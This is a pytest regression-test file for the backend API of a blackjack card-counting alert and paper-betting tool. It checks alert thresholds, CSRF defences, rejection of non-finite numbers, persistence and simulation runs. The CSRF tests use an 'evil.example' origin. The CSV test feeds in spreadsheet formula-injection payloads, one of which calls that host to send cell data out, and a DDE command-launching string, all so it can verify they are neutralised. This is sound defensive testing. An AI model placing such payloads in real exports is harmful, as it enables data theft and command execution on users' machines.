"""Regression tests for the backend-api fix group.

safety#2 / api#0  true_count "opportunity" alert only for a positive, green (or configured yellow) estimate
safety#7 / api#2  CSRF: foreign Origin/Referer rejected on state-changing requests and on /ws; JSON-only bodies
api#3             non-finite numbers (inf / NaN) rejected with 422 (never 200 / 500)
api#4             CSV formula injection neutralised
api#5             bets voided at load are persisted
api#6             in-memory SQLite URL works
api#7             interrupted sim runs are reported as errors (list and get) and marked at shutdown
api#8             paper CI uses the model SD below 30 bets (no zero-width CI)
"""

from __future__ import annotations

import asyncio
import csv
import io
import math
import sqlite3
import threading
import time

import pytest
from fastapi.testclient import TestClient
from starlette.websockets import WebSocketDisconnect

from bjradar.alerts.engine import AlertConfig, AlertEngine
from bjradar.analytics.service import rows_to_csv
from bjradar.api import create_app
from bjradar.api.simruns import SimRunManager
from bjradar.config import Settings
from bjradar.paper.ledger import PaperBet, PaperLedger
from bjradar.storage import Store


def make_settings(tmp_path, **kw) -> Settings:
    base = dict(
        database_url="none",
        providers_enabled=["simulated"],
        sim_tables=2,
        sim_speed=20.0,
        sim_disconnect_prob=0.0,
        frontend_dist=tmp_path / "no-dist",
        data_dir=tmp_path / "data",
    )
    base.update(kw)
    return Settings(**base)


@pytest.fixture
def client(tmp_path):
    with TestClient(create_app(make_settings(tmp_path))) as c:
        yield c


class Clock:
    def __init__(self, t: float = 1_000_000.0) -> None:
        self.t = t

    def __call__(self) -> float:
        return self.t


def row(tc: float, mean: float, cls: str, table: str = "t1") -> dict:
    return {
        "table_id": table,
        "table_name": table,
        "is_simulated": True,
        "condition": cls,
        "count": {"true_count_raw": tc, "running_count": 5, "decks_remaining": 2.0},
        "advantage": {"mean": mean, "lo": mean - 0.006, "hi": mean + 0.006, "classification": cls},
        "wager": {"amount": 0.0},
    }


# ============================================================================ safety#2 / api#0
def test_true_count_on_red_row_is_not_an_opportunity():
    """6:5 table: TC +2.4 crossed the threshold but the estimated advantage is -0.6 % (red)."""
    e = AlertEngine(AlertConfig(), {}, clock=Clock())
    assert e.evaluate_row(row(2.4, -0.006, "red")) == []
    assert e.evaluate_row(row(3.2, -0.0045, "red")) == []
    # yellow (mean > 0 but uncertain) is not an opportunity with the default require_green
    assert e.evaluate_row(row(3.5, 0.002, "yellow")) == []
    # the crossing was not consumed: once the estimate is green (and positive) it fires
    (a,) = e.evaluate_row(row(4.0, 0.003, "green"))
    assert a["kind"] == "true_count" and a["severity"] == "opportunity"
    # and only once while the count stays high
    assert e.evaluate_row(row(4.2, 0.003, "green")) == []


def test_no_opportunity_alert_without_positive_mean_even_if_labelled_green():
    e = AlertEngine(AlertConfig(cooldown_s=0), {}, clock=Clock())
    assert e.evaluate_row(row(5.0, 0.0, "green")) == []
    assert e.evaluate_row(row(5.0, -0.01, "green")) == []
    assert e.evaluate_row(row(5.0, float("nan"), "green")) == []
    bad = row(5.0, 0.01, "green")
    bad["advantage"]["mean"] = None
    assert e.evaluate_row(bad) == []


def test_yellow_qualifies_only_when_configured():
    e = AlertEngine(AlertConfig(cooldown_s=0, require_green=False), {}, clock=Clock())
    assert e.evaluate_row(row(3.0, -0.002, "red")) == []
    (a,) = e.evaluate_row(row(3.0, 0.002, "yellow"))
    assert a["kind"] == "true_count"
    # advantage rule: mean must reach the (positive) threshold, red never qualifies
    e2 = AlertEngine(AlertConfig(cooldown_s=0, require_green=False, kinds={"advantage": True}), {}, clock=Clock())
    assert e2.evaluate_row(row(3.0, 0.004, "red")) == []
    assert [x["kind"] for x in e2.evaluate_row(row(3.0, 0.006, "yellow"))] == ["advantage"]


def test_alert_thresholds_are_bounded():
    for bad in ({"advantage_threshold": 0}, {"advantage_threshold": -0.01}, {"true_count_threshold": float("nan")},
                {"true_count_threshold": "NaN"}, {"advantage_threshold": float("inf")}, {"cooldown_s": float("inf")}):
        with pytest.raises(Exception):
            AlertConfig.model_validate(bad)
    assert AlertConfig.model_validate({"advantage_threshold": 0.001}).advantage_threshold == 0.001


# ============================================================================ safety#7 / api#2
EVIL = "https://evil.example"


def test_csrf_foreign_origin_rejected(client):
    for path in ("/api/paper/reset", "/api/alerts/test"):
        r = client.post(path, headers={"Origin": EVIL, "Content-Type": "application/x-www-form-urlencoded"}, content=b"a=1")
        assert r.status_code == 403, (path, r.status_code)
        assert client.post(path, headers={"Origin": EVIL}).status_code == 403
        assert client.post(path, headers={"Origin": "null"}).status_code == 403
        assert client.post(path, headers={"Referer": EVIL + "/page"}).status_code == 403
    r = client.put("/api/alerts/config", headers={"Origin": EVIL}, json={"cooldown_s": 1})
    assert r.status_code == 403
    assert client.get("/api/alerts/config").json()["cooldown_s"] == 300.0


def test_csrf_non_json_bodies_rejected(client):
    # same-origin / no Origin: still only JSON bodies
    r = client.post("/api/paper/reset", headers={"Content-Type": "application/x-www-form-urlencoded"}, content=b"x=1")
    assert r.status_code == 415
    r = client.post("/api/paper/reset", headers={"Content-Type": "text/plain"}, content=b"")
    assert r.status_code == 415
    r = client.post("/api/paper/enable", headers={"Content-Type": "text/plain"}, content=b'{"enabled": true}')
    assert r.status_code == 415
    r = client.post("/api/paper/enable", headers={"Content-Type": "multipart/form-data; boundary=x"}, content=b"--x--")
    assert r.status_code == 415
    # a body without any Content-Type is refused as well
    r = client.post("/api/paper/enable", content=b'{"enabled": true}')  # httpx sends no Content-Type here
    assert r.status_code == 415
    r = client.post("/api/paper/enable", content=b'{"enabled": true}', headers={"Content-Type": ""})
    assert r.status_code == 415
    assert client.get("/api/paper/summary").json()["enabled"] is False


def test_csrf_legitimate_requests_still_work(client):
    # the bundled frontend: same origin (or the Vite dev origin) and always a JSON content type
    # (body-less actions send `{}`)
    J = {"Content-Type": "application/json"}
    assert client.post("/api/paper/reset", json={}).status_code == 200
    assert client.post("/api/paper/reset", json={}, headers={"Origin": "http://testserver"}).status_code == 200
    assert client.post("/api/paper/reset", json={}, headers={"Origin": "http://localhost:5173"}).status_code == 200
    assert client.post("/api/paper/reset", headers=J).status_code == 200
    assert client.post("/api/alerts/test", json={}, headers={"Referer": "http://testserver/alerts"}).status_code == 200
    r = client.post("/api/paper/enable", json={"enabled": True}, headers={"Origin": "http://127.0.0.1:5173"})
    assert r.status_code == 200 and r.json()["enabled"] is True
    r = client.post("/api/paper/enable", content=b'{"enabled": false}', headers={"Content-Type": "application/json; charset=utf-8"})
    assert r.status_code == 200 and r.json()["enabled"] is False
    # GETs are never blocked (CORS hides cross-site responses)
    assert client.get("/api/health", headers={"Origin": EVIL}).status_code == 200


def test_csrf_bodyless_post_without_json_content_type_rejected(client):
    # A cross-site <form method=post> with no fields sends no body; it must still be refused, because
    # a browser can only attach application/json after a CORS preflight the server never grants.
    client.post("/api/paper/enable", json={"enabled": True})
    assert client.post("/api/paper/reset").status_code == 415
    assert client.post("/api/alerts/test").status_code == 415
    assert client.post("/api/paper/reset", headers={"Origin": "http://testserver"}).status_code == 415
    assert client.get("/api/paper/summary").json()["enabled"] is True


def test_ws_foreign_origin_rejected(client):
    with pytest.raises(WebSocketDisconnect) as ei:
        with client.websocket_connect("/ws", headers={"Origin": EVIL}) as ws:
            ws.receive_json()
    assert ei.value.code == 1008
    for origin in (None, "http://testserver", "http://localhost:5173"):
        with client.websocket_connect("/ws", headers={"Origin": origin} if origin else {}) as ws:
            assert ws.receive_json()["type"] == "snapshot"


def test_configured_origin_allowed(tmp_path):
    with TestClient(create_app(make_settings(tmp_path, cors_origins=["https://radar.example"]))) as c:
        assert c.post("/api/paper/reset", json={}, headers={"Origin": "https://radar.example"}).status_code == 200
        assert c.post("/api/paper/reset", json={}, headers={"Origin": "http://localhost:5173"}).status_code == 403


# ============================================================================ api#3
def _put(client, path: str, raw: str):
    return client.put(path, content=raw.encode(), headers={"Content-Type": "application/json"})


def test_non_finite_numbers_rejected(client):
    before = client.get("/api/settings").json()
    for raw in ('{"stale_after_s": 1e309}', '{"stale_after_s": NaN}', '{"stale_after_s": "Infinity"}', '{"stale_after_s": 1e9}',
                '{"min_card_confidence": NaN}'):
        r = _put(client, "/api/settings", raw)
        assert r.status_code == 422, (raw, r.status_code, r.text)
    assert client.get("/api/settings").json() == before

    a_before = client.get("/api/alerts/config").json()
    for raw in ('{"true_count_threshold": "NaN"}', '{"true_count_threshold": NaN}', '{"advantage_threshold": 1e309}',
                '{"advantage_threshold": 0}', '{"cooldown_s": Infinity}'):
        r = _put(client, "/api/alerts/config", raw)
        assert r.status_code == 422, (raw, r.status_code, r.text)
    assert client.get("/api/alerts/config").json() == a_before

    b_before = client.get("/api/betting/config").json()
    for raw in ('{"max_wager": 1e309}', '{"kelly_fraction": 1e309}', '{"bankroll": "NaN"}', '{"max_wager": "-Infinity"}',
                '{"base_unit": NaN}'):
        r = _put(client, "/api/betting/config", raw)
        assert r.status_code == 422, (raw, r.status_code, r.text)
        r.json()  # the error body is valid JSON
    assert client.get("/api/betting/config").json() == b_before
    assert _put(client, "/api/betting/config", "[1, 2]").status_code == 422

    for raw in ('{"rounds": 2000, "bankroll_units": "Infinity"}', '{"rounds": 2000, "bankroll_units": 1e309}',
                '{"rounds": 2000, "penetration": NaN}'):
        r = client.post("/api/sim/run", content=raw.encode(), headers={"Content-Type": "application/json"})
        assert r.status_code == 422, (raw, r.status_code, r.text)
    r = client.post("/api/sim/compare-penetration", content=b'{"config": {"rounds": 2000}, "penetrations": [0.7, NaN]}',
                    headers={"Content-Type": "application/json"})
    assert r.status_code == 422
    assert client.get("/api/sim/runs").json() == []


def test_finite_values_still_accepted(client):
    r = client.put("/api/settings", json={"stale_after_s": 12.5})
    assert r.status_code == 200 and r.json()["stale_after_s"] == 12.5
    r = client.put("/api/alerts/config", json={"true_count_threshold": 3, "advantage_threshold": 0.01})
    assert r.status_code == 200 and r.json()["advantage_threshold"] == 0.01


# ============================================================================ api#4
def test_csv_formula_injection_neutralised():
    text = rows_to_csv([
        {"table_name": '=HYPERLINK("http://evil.example/?"&A1,"click")', "casino": "+cmd|' /C calc'!A0", "a": "@SUM(1)",
         "b": "-2+3", "c": "\t=1", "n": -5, "x": 1.5, "ok": "Blackjack 1", "d": {"k": "=1"}},
    ])
    rec = next(csv.DictReader(io.StringIO(text)))
    for k in ("table_name", "casino", "a", "b", "c"):
        assert rec[k].startswith("'"), (k, rec[k])
    assert rec["n"] == "-5" and rec["x"] == "1.5" and rec["ok"] == "Blackjack 1"
    assert rec["d"] == '{"k":"=1"}'


# ============================================================================ api#5
def _open_bet(ts: float = 1000.0) -> PaperBet:
    return PaperBet(id="b1", ts=ts, table_id="t", table_name="T", round_id="r1", amount=10.0, units=1.0, true_count=2.0,
                    advantage=0.01, expected_value=0.1, status="open")


def test_load_returns_voided_bets():
    led = PaperLedger(1000)
    voided = led.load([_open_bet().to_row()])
    assert [b.id for b in voided] == ["b1"] and voided[0].status == "void"
    assert led.summary()["void_bets"] == 1


def test_voided_bets_are_persisted_at_startup(tmp_path):
    db = tmp_path / "bj.db"
    url = f"sqlite+aiosqlite:///{db}"

    async def seed() -> None:
        st = Store(url)
        await st.init()
        await st.write_batch(paper_bets=[_open_bet().to_row()])
        await st.close()

    asyncio.run(seed())
    with TestClient(create_app(make_settings(tmp_path, database_url=url))) as c:
        assert c.get("/api/paper/summary").json()["void_bets"] == 1
        exported = list(csv.DictReader(io.StringIO(c.get("/api/analytics/export.csv?kind=paper").text)))
        assert [r["status"] for r in exported if r["id"] == "b1"] == ["void"]
    con = sqlite3.connect(db)
    try:
        assert con.execute("select status from paper_bets where id='b1'").fetchall() == [("void",)]
    finally:
        con.close()


def test_invalid_persisted_settings_fall_back_to_safe_defaults(tmp_path):
    url = f"sqlite+aiosqlite:///{tmp_path / 'bj.db'}"

    async def seed() -> None:
        st = Store(url)
        await st.init()
        await st.set_setting("settings", {"stale_after_s": float("inf"), "tc_rounding": "half"})
        await st.set_setting("alert_config", {"advantage_threshold": -0.01, "true_count_threshold": 1.0})
        await st.close()

    asyncio.run(seed())
    with TestClient(create_app(make_settings(tmp_path, database_url=url))) as c:
        s = c.get("/api/settings").json()
        assert s["stale_after_s"] == 30.0 and s["tc_rounding"] == "half"
        a = c.get("/api/alerts/config").json()
        assert a["advantage_threshold"] == 0.005 and a["true_count_threshold"] == 2.0


# ============================================================================ api#6
async def test_in_memory_sqlite_store():
    st = Store("sqlite+aiosqlite:///:memory:")
    await st.init()
    await st.set_setting("k", 1)
    assert await st.all_settings() == {"k": 1}
    await st.write_batch(paper_bets=[_open_bet().to_row()])
    assert [r["id"] for r in await st.list_paper_bets()] == ["b1"]
    await st.close()


def test_in_memory_sqlite_app_starts(tmp_path):
    with TestClient(create_app(make_settings(tmp_path, database_url="sqlite:///:memory:"))) as c:
        assert c.put("/api/settings", json={"stale_after_s": 15}).status_code == 200
        assert c.get("/api/health").json()["status"] == "ok"


# ============================================================================ api#7
async def test_persisted_unfinished_run_is_reported_interrupted_in_list(tmp_path):
    st = Store(f"sqlite+aiosqlite:///{tmp_path / 'bj.db'}")
    await st.init()
    await st.save_sim_run({"run_id": "old1", "kind": "simulation", "status": "queued", "progress": 0.0, "config": {},
                           "result": None, "error": None, "created_ts": time.time(), "finished_ts": None})
    mgr = SimRunManager(st)
    (item,) = await mgr.list()
    assert item["status"] == "error" and item["error"] == "interrupted by a restart"
    assert (await mgr.get("old1"))["status"] == "error"
    await mgr.close()
    await st.close()


async def test_close_marks_in_flight_runs_as_error(tmp_path, monkeypatch):
    import bjradar.api.simruns as simruns

    release = threading.Event()

    def blocking(cfg, progress):
        release.wait(10)
        raise RuntimeError("released")

    monkeypatch.setattr(simruns, "run_simulation", blocking)
    st = Store(f"sqlite+aiosqlite:///{tmp_path / 'bj.db'}")
    await st.init()
    mgr = SimRunManager(st)
    run_id = mgr.submit(mgr.validate({"rounds": 1000}))
    for _ in range(200):
        if mgr.runs[run_id]["status"] == "running":
            break
        await asyncio.sleep(0.01)
    assert mgr.runs[run_id]["status"] == "running"
    await mgr.close()
    release.set()
    rec = await st.get_sim_run(run_id)
    assert rec["status"] == "error" and "interrupted" in rec["error"]
    mgr2 = SimRunManager(st)
    (item,) = await mgr2.list()
    assert item["status"] == "error"
    await mgr2.close()
    await st.close()


# ============================================================================ api#8
def test_paper_ci_not_zero_width_for_tiny_samples():
    clk = Clock()
    led = PaperLedger(1000, enabled=True, clock=clk)
    for i in range(2):
        led.bets.append(PaperBet(id=str(i), ts=clk.t, table_id="t", table_name="t", round_id=str(i), amount=20.0, units=2.0,
                                 true_count=2.0, advantage=0.01, expected_value=0.2, status="settled", outcome_net=20.0,
                                 settled_ts=clk.t))
    s = led.summary()
    assert s["sd_per_bet"] == 0.0
    lo, hi = s["ci95_mean_net_per_bet"]
    half = 1.96 * math.sqrt(1.3) * 20.0 / math.sqrt(2)
    assert lo == pytest.approx(20.0 - half) and hi == pytest.approx(20.0 + half) and hi - lo > 1
    tlo, thi = s["ci95_net_total"]
    assert thi - tlo > 1
    assert "model SD" in s["ci_basis"]
    assert led.__class__(1000).summary()["ci95_mean_net_per_bet"] is None


def test_replay_rows_never_produce_alerts():
    from bjradar.alerts.engine import AlertEngine

    eng = AlertEngine()
    row = {"table_id": "rp", "table_name": "Recorded", "url": "https://casino.example/live/bj7",
           "is_simulated": False, "source": "replay", "is_replay": True,
           "count": {"status": "valid"}}
    assert eng.on_notice(row, "new_shoe", "New shoe confirmed") == []
    assert eng.on_connection(row, "connected", "disconnected", "lost") == []
    live = dict(row, source="structured", is_replay=False)
    assert eng.on_notice(live, "new_shoe", "New shoe confirmed")  # a live table still notifies
